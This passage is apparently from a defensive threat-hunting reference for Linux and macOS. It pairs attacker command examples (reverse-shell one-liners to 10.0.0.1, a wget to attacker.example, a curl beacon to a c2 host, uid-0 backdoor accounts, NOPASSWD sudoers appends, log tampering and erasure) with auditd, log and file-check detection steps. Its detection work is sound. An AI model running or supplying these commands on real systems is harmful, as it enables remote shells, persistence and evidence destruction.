unshare -U -r /bin/sh                         # map uid 0 inside a new user namespace
```

**What it does / why it is suspicious:**

- `-r/--map-root-user` maps the calling uid to root inside a new user namespace (unprivileged "root"), `-p` creates a PID namespace (`--fork` makes the child the ns init, `--mount-proc` remounts `/proc` so host processes are invisible), `-m` new mount namespace, `-n` new network namespace, `-U` new user namespace.
- Attackers use it for container breakout when seccomp allows `unshare`, to run as namespace-root, and to hide process siblings/mounts from host monitoring.

**How to detect:**

- kernel audit rules `-S unshare` / `-S setns`, container runtimes default-deny `unshare` via seccomp (look for audit SECCOMP violations), EDR process tree webserver→unshare→bash, `ausearch -sc unshare`.

### update-rc.d

**Example command (attacker usage):**

```bash
update-rc.d evil defaults 99 01       # S99evil start / K01evil stop links across runlevels
update-rc.d evil enable
update-rc.d -f evil remove            # remove the links after use (cleanup)
```

**What it does / why it is suspicious:**

`defaults` creates `/etc/rc?.d/S??evil` links so the service starts at every boot level (legacy SysV persistence that still runs where systemd sysv compat is enabled), `-f remove` deletes the links, indicator cleanup.

**How to detect:**

- new symlinks in `/etc/rc*.d/` cross-checked against package-manager file lists (`dpkg -S /etc/rc*.d/*`), auditd `EXECVE` on `update-rc.d`, boot logs showing unknown init scripts.

### `useradd`

**Example command (attacker usage):**

```bash
useradd -o -u 0 -g 0 -m -s /bin/bash backdoor
useradd -p '$6$salt$hash' -G sudo attacker
```

**What it does / why it is suspicious:**

- `-o -u 0 -g 0` creates a second account with root's UID/GID (full root privileges, different name, no login alarm), `-p` embeds a hash in the CLI (visible in history/audit), `-G sudo` puts the new account straight into the admin group.

**How to detect:**

- auditd `USER_MANAGEMENT` / `USERADD` records, auth.log `useradd[pid]: new user: name=backdoor, uid=0, gid=0`, periodic check `awk -F: '$3==0{print}' /etc/passwd` for duplicate UID 0, process-accounting for `useradd` from non-admin parents.

### `usermod`

**Example command (attacker usage):**

```bash
usermod -aG sudo attacker
usermod -o -u 0 attacker
usermod -s /bin/bash -p '$6$<Place Holder>' victim
```

**What it does / why it is suspicious:**

- `-aG sudo` (or `wheel`/`docker`) grants admin membership, `-o -u 0` duplicates root UID, `-s` swaps the shell to a malicious binary, `-p` sets a known hash, all without creating a new account.

**How to detect:**

- auth.log `usermod[pid]: change user 'attacker'`, auditd USER_MANAGEMENT with `op=modify`, integrity alerts on `/etc/passwd`, `/etc/group`, `/etc/shadow`, alert on `usermod -s` to anything outside `/usr/bin`, `/bin`, `/usr/sbin`.

### `utmpdump`

**Example command (attacker usage):**

```bash
utmpdump /var/run/utmp > /tmp/utmp.txt      # dump current sessions
utmpdump < /tmp/utmp.txt > /var/run/utmp    # regenerate (stripped/injected) wtmp
```

**What it does / why it is suspicious:**

- The tool exists to manipulate utmp-family files, attackers use it to strip their own IP/host entries or plant fake logins, corrupting `last`/`who` output for forensic analysis.

**How to detect:**

- journald `utmpd` errors on truncation, `stat`/`lsattr` shows wtmp/btmp/utmp mtime or size anomalies vs. login volume, EDR file-write on `/var/run/utmp`, `/var/log/wtmp`, `/var/log/btmp`, `last -f /var/log/wtmp` entries whose timestamps don't match auth.log.

### `visudo` / sudoers tampering

**Example command (attacker usage):**

```bash
visudo -c                                        # syntax check only
visudo -f /tmp/backdoor_sudoers                  # edit an alternate file
echo 'pwn ALL=(ALL:ALL) NOPASSWD: ALL' >> /etc/sudoers
```

**What it does / why it is suspicious:**

- `-f` edits a non-default sudoers file (e.g., one staged in /tmp or injected via `/etc/sudoers.d/`), direct appends add passwordless root rules for the attacker's account.

**How to detect:**

- file-integrity watch on `/etc/sudoers` and `/etc/sudoers.d/` (`-w /etc/sudoers -p wa`), auditd CONFIG_CHANGE/USER_MANAGEMENT records, `sudo -l` output diff, grep for `NOPASSWD` lines referencing non-admin users, EDR file-write on `/etc/sudoers*` with parent `bash`/`echo`.

### wget

**Example command (attacker usage):**

```bash
wget --no-check-certificate -q -O /tmp/<Place Holder> http://attacker.example/b64 -e use_proxy=yes
```

**What it does / why it is suspicious:**

- `--no-check-certificate` ignores TLS errors (custom CA used), `-q` quiet, `-O` to dotfile, `-e` runtime config change.

**How to detect:**

- auditd execve with `--no-check-certificate`, EDR child-of-odd-parent, UA string fingerprinting, DNS/HTTP logs to newly-seen domains.

### xargs

**Example command (attacker usage):**

```bash
cat /tmp/hosts.txt | xargs -n1 -P20 curl -s http://c2/beacon   # or: xargs -I{} sh -c "{}"
find /tmp -type f -print0 | xargs -0 rm -f
```

**What it does / why it is suspicious:**

- `-0` handles null-delimited (unusual for non-forensics use), `-n` chunk size, `-P` fan-out, `-I{}` substitution, composes loops that fetch/execute/delete per line.

**How to detect:**

- process tree `xargs → curl|sh|wget|rm`, auditd EXECVE, many short-lived identical child processes (EID 1 bursts), `-P` parallelism spikes process counts.

## 2.3 Hunting Playbook

### Classic Reverse-Shell One-Liners (summary)

| Tool | One-liner (abridged) | Availability / notes |
|---|---|---|
| bash /dev/tcp | `bash -i >& /dev/tcp/10.0.0.1/8080 0>&1` | No binaries needed, most-seen payload |
| bash exec-fd | `0<&196;exec 196<>/dev/tcp/10.0.0.1/4444; sh <&196 >&196 2>&196` | Stable classic, child `sh` with all fds = socket |
| nc (third-party) | `nc -e /bin/sh 10.0.0.1 4444` | `-e` stripped on most modern distros, **does not exist on macOS/BSD**: use mkfifo variant |
| nc + mkfifo | `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f\|/bin/sh -i 2>&1\|nc 10.0.0.1 4444 >/tmp/f` | Works when `-e` is compiled out |
| socat (third-party) | `socat TCP:10.0.0.1:4444 EXEC:/bin/sh,pty,stderr,setsid,sigint,sane` | Full PTY, best shell quality |
| python3 | `python3 -c 'import socket,subprocess,os;s=socket.socket(<Place Holder>);s.connect(("10.0.0.1",4444));os.dup2(s.fileno(),0);<Place Holder>;subprocess.call(["/bin/sh","-i"])'` | Present on nearly all Linux, spawns `/bin/sh` |
| perl | `perl -e 'use Socket;$i="10.0.0.1";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");<Place Holder>;exec("/bin/sh -i");'` | Perl runtime as stager |
| telnet onion | `telnet 10.0.0.1 4444 \| /bin/bash \| telnet 10.0.0.1 4445` | Two connections, stdin/stdout split, evades single-stream checks |
| gawk /inet | `gawk 'BEGIN{s="/inet/tcp/0/10.0.0.1/4444";while(1){printf "> "\|&s; s\|&getline c; if(c){while((c\|&getline)>0) print $0\|&s; close(c)}}}'` | gawk's built-in `/inet` pseudo-file |
| busybox nc | `busybox nc 10.0.0.1 4444 -e /bin/sh` | Common on alpine/embedded, often the only tool |

All tools below are native GNU/Unix (coreutils, util-linux, procps-ng, findutils, bsdmainutils), none are third-party. Package origin noted per row where relevant.

### Persistence

```bash
atq
at -l
ls -la /var/spool/at /var/spool/cron/atjobs 2>/dev/null   # path differs by distro (verify)
```
**Red flags:** Jobs owned by odd users, spool files with recent mtimes, jobs referencing /tmp binaries.

```bash
systemctl list-timers --all
systemctl cat <timer-unit>
```
**Red flags:** `OnCalendar=*:*:*` (every-minute), ExecStart pointing to /tmp or a script, timers enabled but never firing as expected, timers created around incident time.

```bash
systemctl list-unit-files --state=enabled
```
**Red flags:** Units you do not recognize, names mimicking legit units (`sshdd.service`, `systemd-update.service`).

```bash
cat /etc/rc.local
ls -la /etc/rc*.d/ | head -60
ls -la /etc/init.d/ | head -60
```
**Red flags:** rc.local containing curl/exec/odd binaries, S-symlinks in rc*.d pointing to /tmp or unexpected scripts.

```bash
cat ~/.bashrc ~/.bash_profile ~/.profile ~/.zshrc 2>/dev/null
ls -la /etc/profile.d/
cat /etc/profile.d/* 2>/dev/null
grep -R 'LD_PRELOAD\|curl\|wget\|nc \|base64' /etc/profile* /etc/bash.bashrc ~/.bashrc ~/.profile 2>/dev/null
```
**Red flags:** Aliases redefining `ls`/`sudo`, `export LD_PRELOAD=<Place Holder>`, payloads fetched at login, rc files with mtimes near incident.

```bash
cat /root/.ssh/authorized_keys
find /home -name authorized_keys -type f -exec ls -la {} + 2>/dev/null
find /home -name authorized_keys -type f -exec cat {} + 2>/dev/null
```
**Red flags:** Keys you did not create, keys owned by other users, key files with recent mtimes, comments that do not match the account.

```bash
grep -E 'PermitRootLogin|AuthorizedKeysFile|PasswordAuthentication|Include' /etc/ssh/sshd_config
```
**Red flags:** `PermitRootLogin yes`, `AuthorizedKeysFile` pointing somewhere odd, extra `Include` lines pulling in other files.

```bash
cat /etc/ld.so.preload
env | grep -iE 'LD_PRELOAD|LD_AUDIT|LD_LIBRARY_PATH'
```
**Red flags:** Any content at all in /etc/ld.so.preload (normally empty/absent), preload.so in /tmp or /var/tmp, env-based LD_PRELOAD on daemons.

```bash
cat /etc/pam.d/common-auth    # Debian/Ubuntu
cat /etc/pam.d/system-auth    # RHEL
grep -R 'pam_unix\|pam_permit\|pam_exec' /etc/pam.d/ 2>/dev/null
```
**Red flags:** `pam_permit.so` lines, `pam_exec.so` calling a script, duplicated/reordered `pam_unix.so` lines, new files in /etc/pam.d.

```bash
find / -xdev -perm -4000 -type f 2>/dev/null -ls
find / -xdev -perm /6000 -type f 2>/dev/null -ls
```
**Red flags:** +s files in /tmp, /var/tmp, /home, or copies of bash/python with the setuid bit.

```bash
getcap -r / 2>/dev/null
```
**Red flags:** `cap_setuid`/`cap_setgid`/`cap_sys_admin`/`cap_net_admin` on binaries in writable locations or on shells/interpreters (map: ).

```bash
grep -R 'RUN+=\|PROGRAM==' /etc/udev/rules.d/ 2>/dev/null
```
**Red flags:** Rules calling /tmp scripts, relative RUN+= paths (resolved against system dirs, a known trick), rules with recent mtimes.

```bash
ls -la /etc/update-motd.d/ 2>/dev/null
cat /etc/update-motd.d/* 2>/dev/null
ls -la /etc/motd.d/ 2>/dev/null
cat /etc/motd 2>/dev/null # motd.d on RHEL 8+ (verify)
```
**Red flags:** Executable motd scripts that fetch or execute payloads, motd text that looks like miner/ransom messaging.

```bash
ls -la <repo>/.git/hooks/
```
**Red flags:** Any non-`.sample` hook that is executable, especially post-checkout/post-merge/pre-receive (no dedicated ID, map ).

```bash
tmux ls
screen -ls
ls -la /tmp/tmux-* /tmp/screens 2>/dev/null
```
**Red flags:** Sessions owned by odd users, socket files with recent mtimes, sessions in user contexts you did not start.

**Persistence scan order:** cron spools → /etc/cron* → timers → enabled units → rc.local/rc*.d → shell rc → authorized_keys → ld.so.preload → PAM → setuid/caps → udev/motd → at.

### Logs & Audit

```bash
journalctl -xe
```
**Red flags:** Service crashes just before incident timestamps, OOM kills (coinminer memory spikes), repeated restarts of odd units.

```bash
journalctl -k -b          # kernel ring buffer, current boot
journalctl -u sshd --since "2026-08-01" --until "2026-08-02"
journalctl --since "-4h" -p warning..emerg
```
**Red flags:** Kernel module loads (`insmod`), OOM during mining, unexpected network setup messages, unit logs that stop abruptly.

```bash
journalctl -f
```
**Red flags:** Repeating patterns from odd sources, a sudden flood after you start investigating.

```bash
ls -la /var/log/journal/ 2>/dev/null
journalctl --disk-usage
```
**Red flags:** Only `/run/log/journal` (volatile, logs lost on reboot, `Storage=volatile` set by attacker), tiny disk usage vs uptime.

```bash
tail -n 200 /var/log/auth.log    # Debian/Ubuntu
tail -n 200 /var/log/secure      # RHEL
grep -E 'Accepted|Failed password|session opened' /var/log/auth.log | tail -50
```
**Red flags:** Accepted logins from foreign IPs or odd hours, logins for service accounts, `Failed password` bursts followed by `Accepted` (→ ).

```bash
tail -n 100 /var/log/syslog /var/log/messages
```
**Red flags:** Cron entries referencing unknown scripts, `sudo sh -c` invocations, repeated service restarts.

```bash
ls -la /var/log/ | head -40
```
**Red flags:** Zero-byte logs that should have content, logs missing entirely, all logs trimmed to the same date.

```bash
tail -n 100 /var/log/apache2/access.log 2>/dev/null
tail -n 100 /var/log/nginx/access.log 2>/dev/null
grep -E '\.(sh|py|pl|cgi)\??' /var/log/apache2/access.log 2>/dev/null | tail -20
```
**Red flags:** GET/POST to `.php?cmd=`, base64 in query strings, large POSTs to scripts, `curl`/`wget`/`python-requests` user-agents hitting admin paths.

```bash
last -F -a | head -50          # /var/log/wtmp
lastb -F -a | head -30         # /var/log/btmp (root)
lastlog
w
who -u
```
**Red flags:** Logins from IPs outside your ranges, `(unknown)` hosts, `:0` console entries that should not exist, service accounts with recent lastlog entries, double sessions from one user.

```bash
last -f /var/run/utmp
```
**Red flags:** Sessions with no matching network connection, local/pty sessions from odd sources.

```bash
auditctl -l          # ruleset
auditctl -s          # status
```
**Red flags:** `enabled=0` or empty ruleset where policy existed, auditd service stopped.

```bash
ausearch -ts today
ausearch -ts 08/10/2026 02:00:00 -te 08/10/2026 04:00:00   # MM/DD/YYYY format
ausearch -k <custom-key>
```
**Red flags:** execve/write events matching attacker binaries, writes to /etc/cron*, /etc/systemd, /etc/ld.so.preload, authorized_keys.

```bash
ausearch -m avc -ts recent    # SELinux denials
ausearch -m USER_LOGIN -ts today
ausearch -m EXECVE -ts today
```
**Red flags:** AVC denials for suspicious binaries, USER_LOGIN from odd IPs.

```bash
aureport -x
aureport -au
aureport -i
```
**Red flags:** Executables in /tmp topping the exec report, repeated `su`/`sudo` failures, high sshd failure counts.

```bash
auditctl -w /etc/passwd -p wa -k passwd-watch
auditctl -a always,exit -F arch=b64 -S execve -k exec
```
**Red flags:** Rule addition fails with EPERM, auditd down or capability stripped.

```bash
faillock --user <user>        # RHEL 8+/modern (verify on version)
pam_tally2 --user <user>      # legacy, removed on newer Ubuntu/RHEL 9
```
**Red flags:** High fail counts right before a successful login.

```bash
grep -cE 'Failed password' /var/log/auth.log
awk '/Failed password/ {print $(NF-3)}' /var/log/auth.log | sort | uniq -c | sort -rn | head
```
**Red flags:** One IP dominating the list.

```bash
cat /etc/logrotate.conf
ls -la /etc/logrotate.d/
ls -la /var/lib/logrotate/status /var/lib/logrotate.status 2>/dev/null
```
**Red flags:** Retention shortened or rotation disabled after hardening, state file wiped, rotated archives missing. Include rotated files in analysis: `zcat /var/log/auth.log.2.gz | grep<Place Holder>`.

### Bash History & Shells

```bash
history
cat ~/.bash_history 2>/dev/null
cat /root/.bash_history 2>/dev/null
```
**Red flags:** base64 blobs, curl|bash chains, downloads to /tmp, chmod +x, edits to cron/ssh/ld.so.preload, `chattr +i` on logs.

```bash
find /home -maxdepth 2 -name '.bash_history' -exec ls -la {} + 2>/dev/null
stat /root/.bash_history
```
**Red flags:** History missing or 0 bytes for a user who has used the shell, cleared by user or malware, mtime after last session end.

```bash
env | grep -E 'HIST(SIZE|FILE|CONTROL|IGNORE)'
grep -R 'HISTSIZE\|HISTFILE\|HISTCONTROL\|HISTIGNORE' /etc/profile /etc/bash.bashrc /etc/profile.d/ ~/.bashrc 2>/dev/null
```
**Red flags:** `HISTSIZE=0`, `HISTFILE=/dev/null`, `HISTCONTROL=ignorespace`, `HISTIGNORE` covering sensitive commands.

```bash
grep -E 'base64|/dev/tcp|nc |ncat|socat|python.*pty|mkfifo|exec [0-9]<>' /root/.bash_history ~/.bash_history 2>/dev/null
```
**Red flags:** Any match, also `sudo su`, `su -`, `echo<Place Holder> > /etc/cron*`.

| Pattern (history/ps/cmdline) | What it is |
|---|---|
| `bash -i >& /dev/tcp/IP/4444 0>&1` | Bash reverse shell |
| `nc -e /bin/sh IP 4444` / `ncat -e <Place Holder>` | Netcat backdoor shell |
| `socat TCP:IP:4444 EXEC:/bin/sh` | Socat shell |
| `python3 -c 'import socket,pty,subprocess,os; <Place Holder>'` | Python reverse shell / PTY |
| `perl -e 'use Socket;<Place Holder>'` / `ruby -rsocket -e'<Place Holder>'` / `php -r '$sock=<Place Holder>'` | Interpreter one-liner shells |
| `base64 -d <<< <blob> \| bash` | Obfuscated payload execution |
| `curl -s URL \| bash` / `wget -O- URL \| sh` | Remote pipe-to-shell loader |
| `mkfifo /tmp/f; cat /tmp/f \| /bin/sh -i 2>&1 \| nc IP 4444 > /tmp/f` | FIFO relay shell |
| `exec 5<>/dev/tcp/IP/4444; cat <&5 \| while read l; do $l 2>&5 >&5; done` | FD-based shell |
| `nohup <cmd> &` / `setsid <cmd>` / `<cmd> &>/dev/null` | Detached silent execution |
| `sh -i` | Interactive shell spawn |

**Note:** History misses commands run via script files, non-interactive sessions, and (with HISTCONTROL) leading-space commands, check ps/auditd/journald for those.

### Files & Artifacts

```bash
ls -la /tmp /dev/shm /var/tmp
find /tmp /dev/shm /var/tmp -xdev -type f -perm -u+x 2>/dev/null -ls
```
**Red flags:** Executable files there, hidden-dot binaries, scripts with recent mtimes, files owned by odd users.

```bash
find / -xdev -type f -mmin -60 2>/dev/null -ls | head -60
find /home /tmp /var/tmp /etc /opt /usr/local -xdev -type f -mtime -7 2>/dev/null -ls | head -80
```
**Red flags:** New binaries/scripts in /etc or /usr/local, new.so files, new executables in home dirs.

```bash
find / -xdev -type f -newer /etc/hostname 2>/dev/null | head -80
```
**Red flags:** Config files (cron, systemd, pam, sshd) modified after baseline.

```bash
find /tmp /var/tmp /dev/shm /home -name '.*' -type f 2>/dev/null | head -60
```
**Red flags:** Dot-prefixed binaries/scripts (`.x`, `.cache-*`), hidden executables.

```bash
stat -c '%n | mtime=%y | ctime=%z | birth=%w' <FILE>
```
**Red flags:** mtime backdated while ctime is recent (`touch -d`/`touch -r` copies mtime but cannot spoof ctime or birth). Birth may be blank on some filesystems (tmpfs, older XFS).

```bash
lsattr <FILE>
lsattr -d <DIR>
chattr +i <FILE>    # immutable flag, do not set on live evidence
```
**Red flags:** `i` flag on logs, cron files, or binaries.

```bash
file /tmp/<suspicious>
strings -a -n 10 /tmp/<suspicious> | head -40
```
**Red flags:** ELF/script mismatch with the filename, embedded URLs/IPs/base64, `socket`/`connect`/`/bin/sh` strings, UPX-packed binaries with few strings.

```bash
sha256sum /tmp/<suspicious>
md5sum /tmp/<suspicious>
```
**Red flags:** A hit in threat intel, hash and timestamp everything before cleanup.

```bash
dpkg -V | head -50          # Debian/Ubuntu
rpm -Va | head -80          # RHEL
debsums -s                  # Debian, if debsums package installed
```
**Red flags:** Mismatches on binaries in /usr/bin, /bin, /sbin, /usr/lib (config-file diffs marked `c` are normal), replaced binaries.

```bash
lsof +L1                     # root, all deleted-but-open files
lsof +L1 | grep -E 'DEL|deleted'
```
**Red flags:** Executables or.so files `(deleted)` held open by running processes.

```bash
ls -l /proc/<PID>/exe    # look for "(deleted)"
cp /proc/<PID>/exe /evidence/payload
```
**Red flags:** `(deleted)`, active evasion, recover, hash, and reverse it.

```bash
lsmod | head -30
modinfo <module> | head -12
dmesg -T | grep -iE 'insmod|module' | tail -30
```
**Red flags:** Unknown modules, modules loaded from /tmp, module paths under writable dirs, load events just before odd behavior.

```bash
bpftool prog list 2>/dev/null
bpftool net show 2>/dev/null
ls -la /sys/fs/bpf 2>/dev/null
```
**Red flags:** eBPF programs attached to syscalls/traffic on a host that should not have them, odd pinned maps in /sys/fs/bpf. Note: container/network tooling legitimately uses some eBPF, compare against baseline.

### Services & Boot

```bash
systemctl list-units --type=service --state=running
systemctl list-unit-files --state=enabled --type=service
```
**Red flags:** Unrecognized services, names mimicking legit ones (`sshdd`, `systemd-update`), units with recent install times.

```bash
systemctl status <unit>
systemctl cat <unit>
```
**Red flags:** `ExecStart` with `bash -c`, curl, base64, or paths in /tmp, unusual `User=`/`Group=`, `StandardOutput=null` or append-to-/dev/null, unit started right after incident time.

```bash
ls -la /etc/systemd/system/ | head -50
ls -la /etc/systemd/system/*.wants/ 2>/dev/null | head -60
```
**Red flags:**.service/.timer files with recent mtimes.wants symlinks pointing at /etc/systemd/system files, duplicate unit names with different content.

```bash
grep -R 'ExecStart.*\(/tmp\|curl\|wget\|base64\|bash -c\)' /etc/systemd/system/ 2>/dev/null
```
**Red flags:** Any hit.

```bash
cat /etc/ld.so.preload   # cross-reference Section 3
find /etc/systemd/system -name '*.service' -mtime -7 2>/dev/null
```
**Red flags:** Non-empty ld.so.preload, unit files modified during the incident window.

### Users & Auth

```bash
awk -F: '$3==0{print}' /etc/passwd
getent passwd 0
```
**Red flags:** Any account besides root with UID 0.

```bash
awk -F: '($2==""){print "EMPTY PW: "$1}' /etc/shadow
grep '^+:' /etc/passwd /etc/shadow
```
**Red flags:** Empty password field (should be `!` or `*`), `+` entries, the classic NIS injection backdoor.

```bash
ls -la /etc/passwd /etc/shadow /etc/group
awk -F: '{print $1":"$3":"$4":"$7}' /etc/passwd | sort
```
**Red flags:** passwd/shadow world-writable or oddly owned, login shells on service accounts (www-data → /bin/bash), duplicate UIDs, new usernames at the end of the file.

```bash
for u in $(cut -d: -f1 /etc/passwd)
do
  grep -q "^$u:" /etc/shadow || echo "no shadow entry: $u"
done
```
**Red flags:** Any user without a shadow entry.

```bash
sudo -l
visudo -c
grep -R 'NOPASSWD\|ALL=(ALL)' /etc/sudoers /etc/sudoers.d/ 2>/dev/null
ls -la /etc/sudoers.d/
```
**Red flags:** `NOPASSWD: ALL` for non-admin users, `ALL=(ALL:ALL)` for odd usernames, new/world-writable files in /etc/sudoers.d.

```bash
getent group sudo wheel docker
getent passwd | awk -F: '$1!="root" && $3<1000 {print}' | head -20
```
**Red flags:** Unexpected members in sudo/wheel/docker (docker membership ≈ root), system-range UIDs with login shells.

```bash
lastlog | grep -v 'Never logged in'
last -a -F | head -30
```
**Red flags:** Service accounts with recent logins, logins from unusual IPs, logins after an account was disabled.

```bash
passwd -S <user>
stat /etc/passwd /etc/shadow
```
**Red flags:** `P` (usable password) on accounts that should be locked, `N` (no password) on anything, passwd/shadow mtimes near the incident window.

# 3. macOS

*Scope: macOS 11+ / Apple Silicon. Most commands need `sudo`, unified-log depth and TCC queries need Full Disk Access (FDA).*

This section has three parts: **Tool Catalog A-Z** (every native macOS tool with its suspicious flags), **Tool Details A-Z** (deep dives on the most-abused tools) and **Hunting Playbook** (triage commands by topic).

## 3.1 Native Tool Catalog A-Z, Suspicious Parameters

Native macOS command-line tools (macOS 10.15 and later), listed A-Z with the flags attackers abuse. Third-party tools are marked.

| Tool | Normal purpose | Suspicious flags / parameters | Attacker use (why it is a red flag) |
|---|---|---|---|
| arp | Display/manipulate ARP cache | `-a`<br>`-s <ip> <mac>`<br>`-d <ip>` | ARP table recon, static entries prepare ARP-poisoning/MITM groundwork |
| at | One-shot scheduled jobs (atrun) | `at -f <script> now`<br>`echo cmd \| at now + 1 minute`<br>`atq`<br>`atrm`<br>`batch` | Fire-and-forget timed payload, does not survive reboot, but evades review, `atq` lists attacker jobs |
| automator | Run Automator workflows | `automator -i <input> <file>.workflow` | `.workflow` in a phishing zip runs shell actions on double-click, runs in user context |
| chflags | Set BSD file flags | `hidden`<br>`uchg`<br>`schg`<br>`nouchg`<br>`nohidden`<br>`-R` | `hidden` hides files from Finder (still on disk), immutable `uchg`/`schg` block deletion/alteration of malware and logs |
| chmod | Change permissions | `4755`<br>`u+s`<br>`g+s`<br>`777`<br>`-R` | Setuid-root for privilege/persistence, loosen ACLs for tampering or hiding files |
| codesign | Sign, verify, and inspect code signatures | `-s -`<br>`-f`<br>`--deep`<br>`--timestamp=none`<br>`-i` | Re-signs dropped binaries with ad-hoc signature to pass basic signature checks after stripping quarantine, `--deep` signs bundled payloads, `--timestamp=none` skips Apple notarization timestamp |
| cron / crontab | Scheduled user jobs | `echo '<job>' \| crontab -`<br>`crontab -u <otheruser>`<br>`crontab -r`<br>`crontab -l`<br>`crontab <file>` | Persistence/C2 beacon without launchd, `crontab -` writes jobs with no editor trace, `-u` targets other users |
| csreq | Display/convert code-signing requirement files | `-r <reqfile>`<br>`-t` | Recon: dumps signing requirements to craft matching/forged requirement strings |
| csrutil (cross-ref, see Section: Security Tools) | SIP control (recoveryOS) | `disable`<br>`enable`<br>`status` | Disable SIP to strip runtime protections, full catalog in Security Tools section |
| defaults | Read/write preferences and arbitrary plists | `defaults write <plist-path> <key> <value>`<br>`defaults delete`<br>`defaults read`<br>`defaults import/export`<br>`defaults write com.apple.LaunchServices LSQuarantine -bool false` | Persistence by writing LaunchAgent plist keys, disables quarantine/Gatekeeper prompts, loginwindow hijacks |
| dig | DNS queries (native `/usr/bin/dig`) | `<domain>`<br>`+short`<br>`TXT`<br>`-x <ip>` | Resolve C2 domains, enumerate records, TXT queries can carry exfil payloads |
| diskutil | Disk/volume management | `list`<br>`eraseDisk <fs> <name> /dev/diskX`<br>`secureErase [0-3] diskX`<br>`mount`<br>`unmount`<br>`rename` | Wipe evidence on internal/removable media, mount/unmount attacker volumes, rename volumes to blend in |
| ditto | Copy files, create/extract archives | `-c -k <dir> <zip>`<br>`-x -k <zip> <dir>`<br>`--keepParent` | Archive for staging/exfil, **strips quarantine xattr**: a Gatekeeper bypass for dropped payloads |
| dscacheutil | Query/flush directory-service and DNS caches | `-q user`<br>`-q group`<br>`-q host`<br>`-flushcache` | Account/host enumeration, cache flush after creating accounts or poisoning host entries to cover tracks |
| dscl | Directory service CLI (brief, full detail in mac-1) | `-passwd /Users/<u> <pw>`<br>`-create /Users/<u>`<br>`-append /Groups/admin GroupMembership <u>` | Password reset, local account creation, admin add, see mac-1 |
| dseditgroup | Edit local group membership | `-o edit -a <user> -t user admin`<br>`-o create` | Adds attacker account to `admin`/`_developer` group → local privilege escalation |
| Emond (config ref) | Apple Event Monitor daemon (unsupported/legacy) | `/etc/emond.d/rules/*.plist`<br>`enabled`<br>`eventTypes`<br>`startup`<br>`login`<br>`criteria`<br>`actions: [{action:"run", command, arguments}]`<br>`/etc/emond.d/emond.plist` | Root persistence: rules run arbitrary commands on system events, documented malware abuse |
| /etc/periodic | Root maintenance scripts (daily/weekly/monthly) | `/etc/periodic/daily`<br>`/etc/periodic/weekly`<br>`/etc/periodic/monthly`<br>`periodic daily` | Root persistence via launchd `com.apple.periodic-*`, scripts run as root |
| fdesetup | FileVault full-disk encryption management | `disable`<br>`list`<br>`remove -user <u>`<br>`add -user <u>`<br>`changerecovery` | `disable` turns off disk encryption (data theft/anti-forensics prep), `list`/`remove` enumerates or locks out FileVault users |
| find | File-tree search | `-name/-iname "*.pem" "*.key" "*token*"`<br>`-perm -4000`<br>`-mtime -N`<br>`-size <n>`<br>`-exec <cmd> \;`<br>`-delete` | Hunt secret files and SUID binaries, `-exec` runs payloads (LOLBin exec), `-delete` wipes evidence |
| fs_usage | Trace file/network syscalls (root) | `-w`<br>`-f network`<br>`-p <pid>` | Watch which files sensitive processes read (keychain, credential stores, documents) for passive targeting |
| hdiutil | Create/attach/convert disk images | `attach <dmg>`<br>`attach -nobrowse -readonly`<br>`create -encryption AES-256 <Place Holder>`<br>`convert -format UDZO`<br>`detach <dev>` | Stage malware via DMG, mount attacker volume, build encrypted container for staging/exfil |
| ifconfig | Query/configure interfaces (set ops root) | `en0 <ip> netmask <mask>`<br>`en0 up/down`<br>`en0 ether <mac>` | Manual IP assignment evades DHCP logs, interface down breaks EDR network events, MAC spoofing evades NAC/device inventory |
| installer | Install .pkg bundles | `-pkg x.pkg -target /`<br>`-allowUntrusted`<br>`-verboseR`<br>`-volume`<br>`-lang`<br>`-pkginfo`<br>`-query` | Installs spoofed/malicious pkgs, preinstall/postinstall scripts run as root, `-allowUntrusted` installs signature-invalid package |
| ipconfig (mac) | macOS DHCP/interface helper (not Linux-style) | `getifaddr <if>`<br>`getpacket <if>`<br>`set <if> DHCP` | Enumerate lease-assigned IP/gateway/DNS for targeting, renew leases to force address churn |
| kextload | Legacy kext loader (removed from modern macOS) | `kextload /path/foo.kext` | Legacy (pre-Catalina) kext injection, treat its execution on 10.15+ as anomalous |
| kextstat | List loaded kexts, deprecated | `-l`<br>`-b <id>`<br>`-k` | Post-infection recon: check for rogue/unsigned kexts with load addresses |
| kextunload | Legacy kext unloader (removed from modern macOS) | `kextunload -b <bundle-id>` | Unloads security/AV kexts or hides a kext implant |
| kextutil | Load/test kexts, legacy, kext loading deprecated since 10.15 | `-l`<br>`-t`<br>`-b <bundle-id>`<br>`-n` | Legacy path to inject untrusted kexts, still abused on older/approved-kext systems |
| kmutil | Manage kernel collections and kext loading | `load -p <path>`<br>`kickstart -p <path>`<br>`configure-boot -c <object>`<br>`unload -b <id>` | Loads attacker-controlled kext from non-system path (kernel implant), kickstart re-loads kext without reboot |
| launchctl | Control launchd jobs | `bootstrap gui/$(id -u) <plist>`<br>`bootstrap system <plist>`<br>`bootout`<br>`load -w`<br>`-F`<br>`unload -w`<br>`kickstart -k [-p]`<br>`setenv`<br>`enable/disable`<br>`print`<br>`submit`<br>`submit -l <label> -- <cmd>` | Persistence via LaunchAgents/Daemons, respawn killed payloads (`kickstart -k`), `load -w` overrides `Disabled`, `setenv` poisons child env |
| log | Query/stream/configure unified log | `erase --all`<br>`config --mode off --subsystem <sub>` | `log erase --all` wipes the forensic log store, `log config --mode off` disables logging for a subsystem (e.g., TCC) to blind detection |
| Login Items (System Events) | Manage login startup apps | `osascript -e 'tell application "System Events" to make login item at end with properties {path:"<Place Holder>", hidden:true}'`<br>`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm` | Silent logon persistence outside LaunchAgents, `hidden:true` avoids UI, `-admin` not required |
| ls | List directory contents | `-la`<br>`-laR`<br>`-O`<br>`-@`<br>`-A` | Reveal hidden files, immutable flags, quarantine/origin xattrs, recursive sweep of directories |
| lsof | List open files/sockets | `-i`<br>`-iTCP -sTCP:LISTEN`<br>`+L1`<br>`-U`<br>`-nP`<br>`-p <pid>` | Find process holding C2 socket, `+L1` reveals binaries running after deletion (self-destruct) |
| mdfind | Spotlight file/text search | `-name <term>`<br>`-onlyin <dir>`<br>`-attr <attr>`<br>`-count`<br>`-live`<br>`"kMDItemWhereFroms == '*'"` | Instantly locate credential/key/config files across the whole disk without directory traversal |
